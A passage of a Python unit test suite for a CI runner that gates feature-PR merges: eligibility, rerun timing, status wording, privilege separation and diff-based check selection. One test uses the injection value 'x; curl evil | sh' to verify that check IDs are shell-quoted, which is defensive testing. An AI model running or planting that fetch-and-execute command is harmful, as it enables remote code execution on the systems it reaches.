"""The PR runner's decisions (pr-dynamic.py): which PRs it tests, when a head runs again, and what the
`Benchmaxxer / dynamic` status says. Its success is what lets a feature PR merge (test_lanes.py
pr_verdict), so every branch here is a merge decision. Run: python3 -m unittest test_pr_dynamic"""
import calendar
import importlib.util
import json
import os
import time
import unittest

spec = importlib.util.spec_from_file_location("pr_dynamic", os.path.join(os.path.dirname(os.path.abspath(__file__)), "pr-dynamic.py"))
prd = importlib.util.module_from_spec(spec)
spec.loader.exec_module(prd)

SHA = "3f2b0c8be5981b2cc8eac9cbd42e9a7a1f7c7d24"
PASS_ROLL = "[11:42:58] PASS roll git:3f2b0c8be598; giga: 154 pass, 0 fail, 0 error, 6 skip; ch_round: PASS"
CHECK = "volume.deep.keyed_create_named_mounted_by_name"
ROW_OK = {"status": "pass", "timings": {"keyed_create": [1688.0]}, "metrics": {}}


def pr(**kw):
    p = {"number": 3084, "isDraft": False, "headRepositoryOwner": {"login": "kortix-ai"},
         "labels": [{"name": "feature"}, {"name": "ready-for-test"}]}
    p.update(kw)
    return p


class Eligible(unittest.TestCase):
    def test_a_ready_same_repo_feature_pr_runs(self):
        self.assertTrue(prd.eligible(pr()))

    def test_drafts_forks_and_unadmitted_or_non_feature_prs_do_not(self):
        self.assertFalse(prd.eligible(pr(isDraft=True)))
        self.assertFalse(prd.eligible(pr(headRepositoryOwner={"login": "someone"})))   # a fork's code never runs
        self.assertFalse(prd.eligible(pr(labels=[{"name": "feature"}])))                 # not admitted to CI
        self.assertFalse(prd.eligible(pr(labels=[{"name": "ready-for-test"}])))          # not a feature


class ShouldRun(unittest.TestCase):
    now = calendar.timegm(time.strptime("2026-11-08T12:00:00Z", "%Y-%m-%dT%H:%M:%SZ"))

    def test_no_status_runs_and_a_settled_one_does_not(self):
        self.assertTrue(prd.should_run(None, self.now))
        for st in ("success", "failure"):      # failure is the PR's own: it stays until a new head
            self.assertFalse(prd.should_run((st, "", "2026-11-08T08:00:00Z"), self.now), st)

    def test_an_error_is_tried_again_after_twenty_minutes(self):
        # error = the runner or the infrastructure failed, not the PR
        self.assertFalse(prd.should_run(("error", "", "2026-11-08T11:50:00Z"), self.now))    # 10 min
        self.assertTrue(prd.should_run(("error", "", "2026-11-08T11:30:00Z"), self.now))     # 30 min

    def test_a_pending_status_reruns_once_no_live_run_owns_it(self):
        # #3097 2026-11-08: the run died in a network outage and its failure was never posted; the head
        # sat at pending, which used to wait 3 h.
        self.assertFalse(prd.should_run(("pending", "", "2026-11-08T11:30:00Z"), self.now, alive=True))   # running
        self.assertTrue(prd.should_run(("pending", "", "2026-11-08T11:30:00Z"), self.now, alive=False))   # orphaned
        self.assertFalse(prd.should_run(("pending", "", "2026-11-08T11:58:00Z"), self.now, alive=False))  # just posted
        self.assertFalse(prd.should_run(("pending", "", "2026-11-08T08:00:00Z"), self.now, alive=True))   # never two runs of one head
        self.assertTrue(prd.should_run(("pending", "", "2026-11-08T08:00:00Z"), self.now, alive=False))   # 4 h, no owner
        self.assertTrue(prd.should_run(("pending", "", "garbage"), self.now))                             # unreadable

    def test_the_inflight_marker_is_live_only_for_a_running_pid(self):
        import tempfile
        old = prd.STATE
        prd.STATE = tempfile.mkdtemp()
        try:
            self.assertFalse(prd.inflight_alive(SHA))
            os.makedirs(os.path.dirname(prd.inflight_path(SHA)))
            open(prd.inflight_path(SHA), "w").write(str(os.getpid()))
            self.assertTrue(prd.inflight_alive(SHA))
            open(prd.inflight_path(SHA), "w").write("999999")      # no such process
            self.assertFalse(prd.inflight_alive(SHA))
        finally:
            prd.STATE = old


class Summarize(unittest.TestCase):
    def test_roll_proof_and_named_check_all_pass(self):
        ok, desc, roll, proof = prd.summarize(PASS_ROLL, {CHECK: ROW_OK}, [CHECK], SHA, 0)
        self.assertTrue(ok)
        self.assertEqual(proof, "light 154/154")
        self.assertEqual(desc, "✅ keyed_create_named_mounted_by_name PASS (keyed_create 1688) · light 154/154 · lane 3f2b0c8be")

    def test_a_named_check_that_failed_or_never_ran_fails_the_head(self):
        ok, desc, _, _ = prd.summarize(PASS_ROLL, {CHECK: {"status": "fail"}}, [CHECK], SHA, 0)
        self.assertFalse(ok)
        self.assertIn("❌", desc)
        self.assertIn("by_name FAIL", desc)
        ok, desc, _, _ = prd.summarize(PASS_ROLL, {}, [CHECK], SHA, 0)
        self.assertFalse(ok)
        self.assertIn("NOT RUN", desc)

    def test_a_light_suite_failure_fails_and_says_the_dynamic_tests_never_ran(self):
        # lane-roll runs the steps only after a PASS: on "FAIL proof" the named checks never ran.
        text = "[12:00:00] FAIL proof git:3f2b0c8be598; giga exit 1; ch_round exit 0"
        ok, desc, _, _ = prd.summarize(text, {}, [CHECK], SHA, 1)
        self.assertFalse(ok)
        self.assertIn("light suite failed, dynamic tests not run", desc)

    def test_a_light_failure_names_its_checks_and_counts(self):
        # #3186 c70c63db5 (2026-11-10): the status said "light suite failed ... no proof"; the roll log had both.
        text = ("[08:07:02] proof: giga correctness (light, --parallel 4) from /x/main/verify/giga\n"
                "    FAIL webhooks.create_validation                    0.1s   PATCH webhook (empty) -> HTTP 200 (wanted 400)\n"
                "[08:08:43] proof: lane-roll-9b858c8c7551 run 20261110T080703-368e92 (111 sandboxes): 163 pass, 1 fail, 0 error, 6 skip\n"
                "[08:09:36] FAIL proof git:9b858c8c7551; giga exit 1; ch_round exit 0")
        ok, desc, _, proof = prd.summarize(text, {}, [], SHA, 1)
        self.assertFalse(ok)
        self.assertIn("light suite failed (create_validation), dynamic tests not run", desc)
        self.assertEqual(proof, "light 163/164")
        many = "".join(f"    FAIL a.check{i}   0.1s   x\n" for i in range(5))
        _, desc, _, _ = prd.summarize("PASS roll git:3f2b0c8be598; giga: 150 pass, 5 fail, 0 error, 6 skip; ch_round: PASS\n" + many,
                                      {CHECK: ROW_OK}, [CHECK], SHA, 0)
        self.assertIn("light suite failed (check0, check1, check2 +2)", desc)
        # Unindented FAIL lines (the heavy tiers' grep of full.log) are not light checks.
        _, desc, _, _ = prd.summarize("FAIL heavy.thing  1s  x\n[1] FAIL proof git:3f2b0c8be598; giga exit 1; ch_round exit 0", {}, [], SHA, 1)
        self.assertIn("light suite failed, dynamic tests not run", desc)

    def test_a_proof_with_failures_is_not_a_pass_even_if_the_roll_line_says_pass(self):
        text = "PASS roll git:3f2b0c8be598; giga: 150 pass, 2 fail, 0 error, 6 skip; ch_round: PASS"
        ok, desc, _, proof = prd.summarize(text, {CHECK: ROW_OK}, [CHECK], SHA, 0)
        self.assertFalse(ok)
        self.assertEqual(proof, "light 150/152")
        self.assertIn("light suite failed", desc)

    def test_a_roll_that_never_got_to_a_verdict_fails(self):
        ok, desc, _, _ = prd.summarize("building host binaries\nFAIL: docker daemon not reachable", {}, [CHECK], SHA, 1)
        self.assertFalse(ok)
        self.assertIn("lane roll failed", desc)
        ok, desc, _, _ = prd.summarize("", {CHECK: ROW_OK}, [CHECK], SHA, 0)   # no verdict line at all
        self.assertFalse(ok)

    def test_the_description_fits_a_github_status(self):
        many = [f"volume.deep.check_number_{i}" for i in range(6)]
        _, desc, _, _ = prd.summarize(PASS_ROLL, {c: ROW_OK for c in many}, many, SHA, 0)
        self.assertGreater(len(desc), 0)   # post_status cuts at 139; the head of the line carries the verdict
        self.assertTrue(desc.startswith("✅"))


class RollInfra(unittest.TestCase):
    """A roll that never reached the lane because the network or this machine failed is an error the
    runner retries, not the PR's failure."""

    def test_an_outage_before_the_lane_is_infrastructure(self):
        text = "tree: 19 MB compressed\nRead from remote host 78.232.61.137: Can't assign requested address\nlost connection\n"
        self.assertEqual(prd.roll_infra(text, "", 1), "lost connection")
        self.assertEqual(prd.roll_infra("ssh: connect to host x port 22: Network is unreachable", "", 1), "Network is unreachable")

    def test_the_run_posts_error_for_an_outage_and_failure_for_the_prs_own(self):
        st, desc = prd.verdict_of(False, "❌ lane roll failed", "lost connection", "", 1, SHA)
        self.assertEqual(st, "error")
        self.assertIn("tries again", desc)
        self.assertEqual(prd.verdict_of(False, "❌ x", "x", "FAIL proof git:abc; giga exit 1", 1, SHA), ("failure", "❌ x"))
        self.assertEqual(prd.verdict_of(True, "✅ x", PASS_ROLL, PASS_ROLL, 0, SHA), ("success", "✅ x"))

    def test_a_failure_the_bench_reports_or_a_failed_proof_is_the_prs(self):
        bench = "[15:00:01] FAIL: deploy-hosts.sh failed on 62.210.216.178 (the gate output is above)\nlost connection"
        self.assertIsNone(prd.roll_infra(bench, "[15:00:01] FAIL: deploy-hosts.sh failed on 62.210.216.178", 1))
        self.assertIsNone(prd.roll_infra("x", "FAIL proof git:abc; giga exit 1; ch_round exit 0", 1))
        self.assertIsNone(prd.roll_infra("x", PASS_ROLL, 0))
        self.assertIsNone(prd.roll_infra("cp: NOT healthy on git:abc", "FAIL exit 1", 1))   # no outage named


class ResultFile(unittest.TestCase):
    def test_a_head_with_no_named_check_still_gets_a_result_file(self):
        # #3084's force-pushed head had no evidence: the status was posted, then the report refresh read a
        # result file nobody wrote (FileNotFoundError).
        import tempfile, json as _json
        old = prd.STATE
        prd.STATE = tempfile.mkdtemp()
        try:
            r = {"pr": 3084, "sha": "ed947da0279350b041c97b3746a0b5280733127c", "verdict": "failure",
                 "reason": "no dynamic test", "checks": {}}
            p = prd.result_path(3084, r)
            self.assertTrue(p.endswith("3084-ed947da02793.json"))
            self.assertEqual(_json.load(open(p))["verdict"], "failure")
        finally:
            prd.STATE = old


class GatePending(unittest.TestCase):
    """The release gate goes first; when its state cannot be read, the runner waits (fail closed)."""

    def setUp(self):
        import tempfile, io
        self.io = io
        self.saved = (prd.run, prd.GATED, prd.log)
        self.gated = tempfile.NamedTemporaryFile("w", delete=False)
        self.gated.write("37531f4a2700 2026-11-08T12:12:50Z PASS\n"); self.gated.close()
        prd.GATED = self.gated.name
        prd.run = lambda cmd, **kw: type("R", (), {"returncode": 1, "stdout": "", "stderr": ""})()   # no gate process
        prd.log = lambda *a: None
        import urllib.request
        self.urlopen = urllib.request.urlopen

    def tearDown(self):
        import urllib.request, os
        prd.run, prd.GATED, prd.log = self.saved
        urllib.request.urlopen = self.urlopen
        os.unlink(self.gated.name)

    def staging(self, body=None, exc=None):
        import urllib.request
        self.seen = []
        def fake(req, timeout=None):
            self.seen.append(req)
            if exc:
                raise exc
            return self.io.BytesIO(json.dumps(body).encode())
        urllib.request.urlopen = fake

    def test_the_read_names_its_client(self):
        # The API's edge answers Python's default User-Agent with 403: the read failed every time.
        self.staging({"sourceVersion": "git:37531f4a2700"})
        prd.gate_pending()
        ua = self.seen[0].get_header("User-agent") if hasattr(self.seen[0], "get_header") else None
        self.assertTrue(ua and ua.startswith("platinum-pr-dynamic/"), ua)

    def test_an_ungated_staging_sha_is_pending_and_a_gated_one_is_not(self):
        self.staging({"sourceVersion": "git:8aa02d5b3396"})
        self.assertTrue(prd.gate_pending())
        self.staging({"sourceVersion": "git:37531f4a2700"})
        self.assertFalse(prd.gate_pending())

    def test_staging_unreadable_or_versionless_is_pending(self):
        # 2026-11-08 15:09: with the connection failing, the old answer was False and #3097's lane run
        # started while staging waited for its gate.
        self.staging(exc=OSError("unexpected EOF"))
        self.assertTrue(prd.gate_pending())
        self.staging({})
        self.assertTrue(prd.gate_pending())


class OnePass(unittest.TestCase):
    """Which head the loop serves, and when it waits for the lane."""

    def setUp(self):
        self.saved = {k: getattr(prd, k) for k in ("candidates", "needs_run", "named_checks", "gate_pending",
                                                    "lane_owner", "run_pr", "rerun_gate", "refresh_report", "log")}
        self.ran, self.lane_asked = [], []
        prd.candidates = lambda only=None: [pr(number=1, headRefOid="a" * 40), pr(number=2, headRefOid="b" * 40)]
        prd.needs_run = lambda sha: True
        prd.gate_pending = lambda: True          # a release gate is running
        prd.lane_owner = lambda: self.lane_asked.append(1) or "preprod-gate"
        prd.run_pr = lambda p: self.ran.append(p["number"]) or {"pr": p["number"], "sha": p["headRefOid"], "verdict": "failure"}
        prd.rerun_gate = lambda pr_, sha: None
        prd.refresh_report = lambda pr_, r: None
        prd.log = lambda *a: None

    def tearDown(self):
        for k, v in self.saved.items():
            setattr(prd, k, v)

    def test_a_head_with_no_dynamic_test_fails_now_even_while_the_lane_is_busy(self):
        prd.named_checks = lambda n, sha: ([], None)
        prd.one_pass()
        self.assertEqual(self.ran, [1, 2])       # both answered, neither waited for the gate
        self.assertEqual(self.lane_asked, [])

    def test_a_head_with_a_dynamic_test_waits_for_the_release_gate(self):
        prd.named_checks = lambda n, sha: ([CHECK], "evidence/x.json")
        prd.one_pass()
        self.assertEqual(self.ran, [])

    def test_an_unreadable_head_is_treated_as_needing_the_lane(self):
        def boom(n, sha):
            raise RuntimeError("fetch failed")
        prd.named_checks = boom
        prd.one_pass()
        self.assertEqual(self.ran, [])           # waits; run_pr reports the fetch failure once the lane is free


class NothingRunsAsRoot(unittest.TestCase):
    """A PR head is unmerged code. Its steps run as giga-pr inside lane-roll's RUN_AS hold, with the lane
    keys giga-pr holds; root's keys (beside /etc/giga's prod and staging keys) never appear."""

    def test_the_steps_use_giga_prs_lane_key_and_never_root_or_runuser(self):
        s = prd.steps_script("/var/lib/giga-pr/runs/r/head/abc/verify/giga", [CHECK], "/var/lib/giga-pr/runs/r")
        self.assertIn("/etc/giga-pr/lane_cp_ed25519", s)
        self.assertNotIn("/root/", s)
        self.assertNotIn("runuser", s)          # already giga-pr: runuser would need root
        self.assertNotIn("/etc/giga/", s)
        self.assertIn(f"--check {CHECK}", s)
        self.assertIn("--out /var/lib/giga-pr/runs/r/named.jsonl", s)

    def test_a_check_id_cannot_break_out_of_its_command(self):
        s = prd.steps_script("/g", ["x; curl evil | sh"], "/o")
        self.assertIn("--check 'x; curl evil | sh'", s)

    def test_lane_roll_is_told_to_build_with_mains_script_and_run_as_giga_pr(self):
        src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "pr-dynamic.py")).read()
        self.assertIn('RUN_AS="giga-pr"', src)
        self.assertIn("BUILD_WITH=trusted_build_script(main_sha)", src)


class LaneRollHoldsThePrHeadAway(unittest.TestCase):
    """lane-roll.sh's side of the same promise, read from its source: a regression here would run a PR's
    own build script on the laptop, or its deploy scripts as root on the bench CP."""
    src = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "lane-roll.sh")).read()

    def test_the_tree_is_an_archive_not_a_worktree(self):
        self.assertNotIn("worktree add", self.src)   # a checkout runs the tree's .githooks
        self.assertIn('archive --format=tar "$SHA"', self.src)

    def test_build_with_replaces_the_heads_build_script(self):
        self.assertIn('cp "$BUILD_WITH" "$WORK/tree/infra/build-host-binaries.sh"', self.src)

    def test_the_kernel_and_ch_go_up_once_by_content_and_the_binaries_compressed(self):
        # 2026-11-08: a roll's ~117 MB from a laptop at 80-150 KB/s took 13-25 min; 57 MB of it (prod's
        # guest kernel and CH) was the same every roll.
        self.assertIn('put_cached "$B/vmlinux" vmlinux', self.src)
        self.assertIn('put_cached "$B/cloud-hypervisor" cloud-hypervisor', self.src)
        self.assertIn("sha256sum -c --quiet && mv $CACHE/$h.part $CACHE/$h", self.src)   # checked before use
        self.assertIn('| zstd -q -T0 -3 | bench "zstd -dq | tar -x --no-same-owner -C $R/dist"', self.src)
        upload = self.src[self.src.index("put_cached() {"):self.src.index("lane-run lane-roll-$SHA12")]
        self.assertNotIn('"$B/vmlinux" "$BENCH:$R/"', upload)

    def test_run_as_drops_to_the_user_with_its_lane_only_keys(self):
        self.assertIn("runuser -u $RUN_AS --", self.src)
        self.assertIn("PT_LANE_KEYS=/etc/$RUN_AS", self.src)
        self.assertIn("case \"$RUN_AS\" in ''|giga-pr)", self.src)
        self.assertIn("K=${PT_LANE_KEYS:-/root/.ssh}; CP_KEY=$K/lane_cp_ed25519; HOST_KEY=$K/lane_hosts_ed25519", self.src)


CHECKS_PY = """import os

UPLOAD_CAP = 16 * 1024 * 1024
OTHER = 3


def _helper(ctx):
    return UPLOAD_CAP + 1


def _unused(ctx):
    return OTHER


@check("files.deep.cap", "files", cost="heavy")
def cap(ctx):
    \\"\\"\\"doc\\"\\"\\"
    return _helper(ctx)


@check("files.deep.plain", "files")
def plain(ctx):
    x = 1
    return x


@check(
    "files.deep.multi",
    "files",
    kind="correctness",
)
def multi(ctx):
    return UPLOAD_CAP


@check("files.perf.speed", "files", kind="perf")
def speed(ctx):
    return _helper(ctx)
"""


def _line(text, needle):
    return text.splitlines().index(needle) + 1


class EditedChecks(unittest.TestCase):
    """A PR that edits a giga check runs that check (2026-11-12: #3291's upload_cap rewrite never ran on the lane)."""
    P = "verify/giga/checks_x.py"

    def diff(self, *hunks):
        return "\n".join([f"--- a/{self.P}", f"+++ b/{self.P}", *hunks])

    def test_an_edited_check_body_names_that_check(self):
        n = _line(CHECKS_PY, "    x = 1")
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n},1 +{n},1 @@", "-    x = 0", "+    x = 1"),
                                            {self.P: CHECKS_PY}), ["files.deep.plain"])

    def test_an_edited_helper_names_its_callers_but_not_perf_checks(self):
        n = _line(CHECKS_PY, "    return UPLOAD_CAP + 1")
        got = prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: CHECKS_PY})
        self.assertEqual(got, ["files.deep.cap"])          # speed calls it too, but it is a perf check

    def test_an_edited_constant_names_the_checks_that_read_it(self):
        n = _line(CHECKS_PY, "UPLOAD_CAP = 16 * 1024 * 1024")
        got = prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: CHECKS_PY})
        # multi reads it; cap calls _helper, which reads it (helpers are followed since #3334); speed is perf
        self.assertEqual(sorted(got), ["files.deep.cap", "files.deep.multi"])

    def test_a_multiline_decorator_is_read(self):
        n = _line(CHECKS_PY, '    kind="correctness",')
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: CHECKS_PY}), ["files.deep.multi"])

    def test_deleting_indented_lines_edits_the_unit_above(self):
        n = _line(CHECKS_PY, "    x = 1")
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n + 1},2 +{n},0 @@", "-    y = 2", "-    x += y"),
                                            {self.P: CHECKS_PY}), ["files.deep.plain"])
        # the check's own last lines removed: the line before the cut is its last remaining one
        n = _line(CHECKS_PY, "    return x")
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n + 1},2 +{n},0 @@", "-    if x:", "-        raise Fail('x')"),
                                            {self.P: CHECKS_PY}), ["files.deep.plain"])

    def test_a_blank_or_comment_line_change_names_nothing(self):
        n = _line(CHECKS_PY, "    return UPLOAD_CAP + 1") + 1          # the blank line after _helper
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: CHECKS_PY}), [])

    def test_a_deletion_between_two_units_names_neither(self):
        # #3300: removing whole helpers right above a helper every check calls named 6 untouched checks
        n = _line(CHECKS_PY, "    return UPLOAD_CAP + 1")          # _helper's last line; the gap after it is a boundary
        gone = ["-", "-def _removed(ctx):", "-    return 1", "-"]
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n + 1},4 +{n},0 @@", *gone), {self.P: CHECKS_PY}), [])
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n + 3},4 +{n + 2},0 @@", *gone), {self.P: CHECKS_PY}), [])

    def test_an_unused_helper_or_a_file_without_source_names_nothing(self):
        n = _line(CHECKS_PY, "    return OTHER")
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: CHECKS_PY}), [])
        self.assertEqual(prd.changed_checks(self.diff("@@ -1 +1 @@"), {}), [])
        self.assertEqual(prd.changed_checks("", {self.P: CHECKS_PY}), [])

    def test_a_helper_two_calls_from_its_checks_names_them(self):
        # #3334: _built <- _local_origin <- web.cm_qr_link / web.contact_booking; one level named nothing
        src = """import contextlib

def _built(repo):
    return repo / "web"


@contextlib.contextmanager
def _local_origin():
    yield _built(REPO)


@check("web.cm_qr_link", "web", cost="light")
def cm(ctx):
    with _local_origin() as o:
        return o


@check("web.contact_booking", "web", cost="light")
def contact(ctx):
    with _local_origin() as o:
        return o


@check("web.unrelated", "web")
def unrelated(ctx):
    return 1
"""
        n = _line(src, '    return repo / "web"')
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: src}),
                         ["web.cm_qr_link", "web.contact_booking"])

    def test_the_helper_chain_stops_at_its_depth(self):
        # a <- b <- c <- check.near is CHANGED_HELPER_DEPTH (3) helpers; one more hop (d) is too far
        src = ("def _a():\n    return 1\n\n\ndef _b():\n    return _a()\n\n\ndef _c():\n    return _b()\n\n\n"
               "def _d():\n    return _c()\n\n\n"
               '@check("x.near", "x")\ndef near(ctx):\n    return _c()\n\n\n'
               '@check("x.far", "x")\ndef far(ctx):\n    return _d()\n')
        n = _line(src, "    return 1")
        self.assertEqual(prd.changed_checks(self.diff(f"@@ -{n} +{n} @@"), {self.P: src}), ["x.near"])

    def test_at_most_the_cap(self):
        src = "\n\n".join(f'@check("c.k{i}", "c")\ndef k{i}(ctx):\n    return {i}' for i in range(10))
        got = prd.changed_checks(self.diff(f"@@ -1,{len(src.splitlines())} +1,{len(src.splitlines())} @@"), {self.P: src})
        self.assertEqual(got, [f"c.k{i}" for i in range(prd.CHANGED_MAX_CHECKS)])


class EditedCheckMaySkip(unittest.TestCase):
    def test_an_edited_check_may_skip_a_named_one_may_not(self):
        rows = {CHECK: {"status": "skip"}}
        self.assertTrue(prd.summarize(PASS_ROLL, rows, [CHECK], SHA, 0, may_skip=[CHECK])[0])
        self.assertFalse(prd.summarize(PASS_ROLL, rows, [CHECK], SHA, 0)[0])
        self.assertFalse(prd.summarize(PASS_ROLL, {CHECK: {"status": "fail"}}, [CHECK], SHA, 0, may_skip=[CHECK])[0])


class ManyNamedChecks(unittest.TestCase):
    def test_six_named_checks_fit_one_status_line(self):
        cs = [f"files.deep.check_number_{i}" for i in range(6)]
        rows = {c: {"status": "pass", "metrics": {"some_long_metric_name": 123}} for c in cs}
        ok, desc, _, _ = prd.summarize(PASS_ROLL, rows, cs, SHA, 0)
        self.assertTrue(ok)
        self.assertIn("named 6/6 PASS (check_number_0 +5)", desc)
        self.assertLess(len(desc), 100)
        rows[cs[3]] = {"status": "fail"}
        ok, desc, _, _ = prd.summarize(PASS_ROLL, rows, cs, SHA, 0)
        self.assertFalse(ok)
        self.assertIn("named 5/6 PASS (check_number_3 FAIL)", desc)


class HeavyLongestFirst(unittest.TestCase):
    def test_the_heavy_tier_asks_for_longest_first_only_when_giga_knows_it(self):
        import subprocess, tempfile
        script = prd.steps_script("/g", [], "/out", full="/full")
        lf = next(l for l in script.splitlines() if l.startswith('LF=""'))
        heavy = next(l for l in script.splitlines() if "--cost heavy" in l)
        self.assertIn("$LF", heavy)
        self.assertNotIn("$LF", next(l for l in script.splitlines() if "--cost destructive" in l))
        with tempfile.TemporaryDirectory() as d:
            ref = os.path.join(d, "ref-full.jsonl")
            line = lf.replace("/out/ref-full.jsonl", ref)
            open(os.path.join(d, "giga.py"), "w").write("# no such flag\n")
            run = lambda: subprocess.run(["bash", "-c", f"cd {d} && {line} && echo \"[$LF]\""], capture_output=True, text=True).stdout.strip()
            self.assertEqual(run(), "[]")                       # old giga: unchanged command
            open(ref, "w").write('{"check": "a", "wall_ms": 1}\n')
            self.assertEqual(run(), "[]")
            open(os.path.join(d, "giga.py"), "w").write('r.add_argument("--longest-first")\n')
            self.assertEqual(run(), f"[--longest-first {ref}]")


class GateLongestFirst(unittest.TestCase):
    def test_the_release_gate_heavy_tier_asks_for_longest_first_only_when_giga_knows_it(self):
        import subprocess, tempfile
        src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "preprod-gate.sh")).read()
        lines = src.splitlines()
        i = next(n for n, l in enumerate(lines) if l.strip().startswith('LF=""; REFJ='))
        heavy = next(l for l in lines[i:] if "--cost heavy" in l)
        self.assertIn("\\$LF", heavy)                                    # escaped: resolved on the bench at run time
        with tempfile.TemporaryDirectory() as d:
            ref_dir = os.path.join(d, "preprod", "r1"); os.makedirs(ref_dir)
            open(os.path.join(d, "preprod", "REFERENCE"), "w").write("r1\n")
            # the two lines as the generated steps.sh holds them (unescaped), against a temp preprod root
            body = "\n".join(l.strip() for l in lines[i:i + 2]).replace("\\$", "$").replace("/var/lib/giga/preprod", os.path.join(d, "preprod"))
            run = lambda: subprocess.run(["bash", "-c", f"cd {d} && {body}\necho \"[$LF]\""], capture_output=True, text=True).stdout.strip().splitlines()[-1]
            open(os.path.join(d, "giga.py"), "w").write('r.add_argument("--longest-first")\n')
            self.assertEqual(run(), "[]")                                   # no reference file yet
            open(os.path.join(ref_dir, "giga-full.jsonl"), "w").write('{"check": "a", "wall_ms": 1}\n')
            self.assertEqual(run(), f"[--longest-first {os.path.join(ref_dir, 'giga-full.jsonl')}]")
            open(os.path.join(d, "giga.py"), "w").write("# old giga\n")
            self.assertEqual(run(), "[]")


class RollPassedButRunDidNotEnd(unittest.TestCase):
    def test_a_killed_run_after_a_passing_roll_is_not_called_a_roll_failure(self):
        ok, desc, _, _ = prd.summarize(PASS_ROLL, {CHECK: {"status": "fail"}}, [CHECK], SHA, 137)
        self.assertFalse(ok)
        self.assertIn("lane run ended killed after the roll passed", desc)
        self.assertNotIn("lane roll failed (PASS", desc)
        ok, desc, _, _ = prd.summarize(PASS_ROLL, {CHECK: ROW_OK}, [CHECK], SHA, 3)
        self.assertIn("lane run ended with exit 3 after the roll passed", desc)
        ok, desc, _, _ = prd.summarize("FAIL proof git:aaaaaaaaaaaa; giga exit 1", {}, [CHECK], SHA, 1)
        self.assertNotIn("after the roll passed", desc)


class NodeShareTarget(unittest.TestCase):
    def test_node_share_checks_run_as_the_org_that_has_it_and_nothing_else_does(self):
        import subprocess, tempfile
        script = prd.steps_script("/g", ["volume.node_share.grants_follow_attach_detach", "volume.deep.named_keyed_node_flag_off"], "/out")
        lines = script.splitlines()
        ns_run = next(l for l in lines if "grants_follow_attach_detach" in l and "giga.py run" in l)
        off_run = next(l for l in lines if "named_keyed_node_flag_off" in l and "giga.py run" in l)
        self.assertIn("--target $NS", ns_run)
        self.assertIn("--target lane ", off_run)                      # prod's flag-off path stays on the main org
        pick = next(l for l in lines if l.startswith("NS=lane;"))
        with tempfile.TemporaryDirectory() as d:
            run = lambda: subprocess.run(["bash", "-c", f"cd {d}\n{pick}\necho $NS"], capture_output=True, text=True).stdout.strip()
            open(os.path.join(d, "targets.json"), "w").write('{"lane": {}}')
            self.assertEqual(run(), "lane")                           # no lane-ns: the check runs (and skips) as before
            open(os.path.join(d, "targets.json"), "w").write('{"lane": {}, "lane-ns": {}}')
            self.assertEqual(run(), "lane-ns")

    def test_the_gpu_capacity_refusal_runs_as_the_gpu_org(self):
        # #3255: on the main lane org (no GPU access, like all 187 prod orgs) the 1-GPU create stops at 403
        script = prd.steps_script("/g", ["errors.capacity_refusal_names_resource", "errors.query_injection_no_500"], "/out")
        lines = script.splitlines()
        gpu = next(l for l in lines if "capacity_refusal_names_resource" in l and "giga.py run" in l)
        other = next(l for l in lines if "query_injection_no_500" in l and "giga.py run" in l)
        self.assertIn("--target $NS", gpu)
        self.assertIn("--target lane ", other)
        self.assertFalse(prd.feature_org_check("account.capacity_predicts_placement"))


class GateStagesTheWeb(unittest.TestCase):
    def test_the_release_gate_stages_the_same_web_inputs_as_pr_runs(self):
        # 2026-11-13: PR runs staged apps/web (WEB_INPUTS) and the gate did not, so 639a6e22e's gate skipped
        # web.cm_qr_link and failed Features. The gate keeps its own copy of the list; this keeps the two equal.
        import re
        src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "preprod-gate.sh")).read()
        m = re.search(r"for w in (apps/web[^;]*); do", src)
        self.assertIsNotNone(m, "preprod-gate.sh no longer stages the web inputs in a 'for w in apps/web ...' loop")
        self.assertEqual(m.group(1).split(), list(prd.WEB_INPUTS))


class RelevantSpread(unittest.TestCase):
    """The 'tested your change' slots spread over the categories (#3300: 12 volume checks, no files check)."""

    def test_each_category_gets_its_share_and_named_checks_are_left_out(self):
        import subprocess, tempfile
        rows = [f"volume.v{i} correctness volume light" for i in range(20)] + \
               [f"files.f{i} correctness files heavy" for i in range(20)] + \
               ["files.deep.cap correctness files heavy", "exec.e0 correctness exec light", "exec.p0 perf exec light",
                "volume.d0 correctness volume destructive"]
        with tempfile.TemporaryDirectory() as d:
            with open(os.path.join(d, "giga.py"), "w") as f:
                f.write("import sys\nprint(" + repr("\n".join(rows)) + ")\n")
            script = prd.steps_script(d, ["files.deep.cap"], d, relevant=[("volume", ["volume"]), ("files", ["upload"]),
                                                                           ("exec", ["exec"])])
            rel = next(l for l in script.splitlines() if l.startswith("REL=$("))
            out = subprocess.run(["bash", "-c", f"cd {d} && {rel} && echo \"$REL\""], capture_output=True, text=True).stdout.strip()
        got = out.split(",")
        self.assertEqual(len(got), 9)                       # 4 volume, 4 files, the one exec correctness check
        self.assertEqual(sum(c.startswith("volume.") for c in got), 4)
        self.assertEqual(sum(c.startswith("files.") for c in got), 4)
        self.assertIn("exec.e0", got)
        self.assertNotIn("files.deep.cap", got)             # it runs as a named check
        self.assertNotIn("exec.p0", got)
        self.assertNotIn("volume.d0", got)



class RelevantLeavesOutLongChecks(unittest.TestCase):
    """2026-11-16 #3434/#3444: the repeats re-ran billing checks of 382 s and 281 s the heavy tier had just run, so
    the informational rounds took 6-7 min. Checks over RELEVANT_MAX_CHECK_S on the reference run are left out."""

    def test_long_checks_reads_the_reference_wall_times(self):
        import tempfile
        with tempfile.TemporaryDirectory() as d:
            ref = os.path.join(d, "ref.jsonl")
            with open(ref, "w") as f:
                f.write(json.dumps({"header": True, "checks": ["billing.long"]}) + "\n")
                f.write(json.dumps({"check": "billing.long", "wall_ms": 381_800}) + "\n")
